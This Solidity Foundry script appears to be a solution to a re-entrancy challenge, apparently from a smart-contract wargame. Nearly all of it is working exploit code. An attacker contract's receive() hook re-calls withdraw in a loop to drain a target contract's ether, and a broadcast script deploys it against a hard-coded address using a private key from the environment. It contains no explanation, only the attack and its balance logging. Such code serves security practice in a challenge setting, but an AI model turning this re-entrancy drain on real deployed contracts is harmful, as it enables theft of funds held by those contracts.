// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import {Reentrance} from "../src/Re-entrancy.sol";
import { Script } from "forge-std/Script.sol";
import { console } from "forge-std/console.sol";

contract Attack{
    Reentrance reentrance;
    constructor(Reentrance _reentrance) public {
        reentrance = _reentrance;
    }

    function _donate() external payable{
        reentrance.donate{value: msg.value}(address(this));
    }

    function _withdraw(uint256 _amount) external {
        reentrance.withdraw(_amount);
    }

    // function _balanceOf() internal view returns(uint256){
    //     return reentrance.balanceOf(address(reentrance));
    // }

    receive() external payable {
        if (address(reentrance).balance > 0) {
            uint256 amount = msg.value; // keep withdrawing same chunk
            if (amount > address(reentrance).balance) {
                amount = address(reentrance).balance;
            }
            reentrance.withdraw(amount);
        }
}
}

contract ReentrancySolution is Script {
    Reentrance reentrance = Reentrance(0x73a140e2c386C2c308b38cDB44823d35cb380a5B);

    function run() external {
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));

        Attack attack = new Attack(reentrance);

        console.log("Balance of attacker: ", address(attack).balance);
        console.log("Balance of contract: ", address(reentrance).balance);

        
        attack._donate{value: 0.001 ether}();
        attack._withdraw(0.001 ether);

        console.log("Balance of attacker: ", address(attack).balance);
        console.log("Balance of contract: ", address(reentrance).balance);
        vm.stopBroadcast();
    }
}